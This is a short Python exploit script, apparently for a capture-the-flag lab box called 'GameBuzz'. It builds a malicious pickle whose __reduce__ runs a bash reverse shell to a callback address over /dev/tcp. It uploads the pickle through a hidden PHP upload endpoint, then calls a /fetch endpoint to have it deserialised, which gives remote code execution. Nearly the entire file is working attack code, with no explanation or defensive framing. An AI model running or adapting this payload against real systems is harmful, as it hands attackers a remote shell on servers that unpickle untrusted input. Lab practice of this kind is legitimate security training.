#!/usr/bin/env python3
"""Upload a pickle to GameBuzz's lab and request its deserialisation."""

import argparse
import ipaddress
import os
import pickle

import requests


class ShellPayload:
    def __init__(self, callback: str, port: int):
        self.callback = callback
        self.port = port

    def __reduce__(self):
        command = (
            "bash -c 'bash -i >& "
            f"/dev/tcp/{self.callback}/{self.port} 0>&1'"
        )
        return os.system, (command,)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("target", help="GameBuzz Lab Machine IPv4 address")
    parser.add_argument("callback", help="local VPN IPv4 address")
    parser.add_argument("--port", type=int, default=4444)
    args = parser.parse_args()

    target = str(ipaddress.IPv4Address(args.target))
    callback = str(ipaddress.IPv4Address(args.callback))
    if not 1 <= args.port <= 65535:
        parser.error("--port must be between 1 and 65535")

    filename = "gamebuzz.pkl"
    remote_path = f"/var/upload/{filename}"
    payload = pickle.dumps(ShellPayload(callback, args.port), protocol=4)
    base = f"http://{target}"

    upload = requests.post(
        f"{base}/secret/upload/script.php",
        headers={"Host": "dev.incognito.com"},
        data={"submit": "Start Upload"},
        files={"the_file": (remote_path, payload, "application/octet-stream")},
        timeout=15,
    )
    print(f"Upload HTTP {upload.status_code}: {upload.text.strip()[:200]}")
    upload.raise_for_status()

    try:
        result = requests.post(
            f"{base}/fetch",
            headers={"Host": "incognito.com"},
            json={"object": remote_path},
            timeout=5,
        )
        print(f"Fetch HTTP {result.status_code}: {result.text.strip()[:200]}")
    except requests.Timeout:
        print("Fetch timed out; check the reverse-shell listener.")


if __name__ == "__main__":
    main()
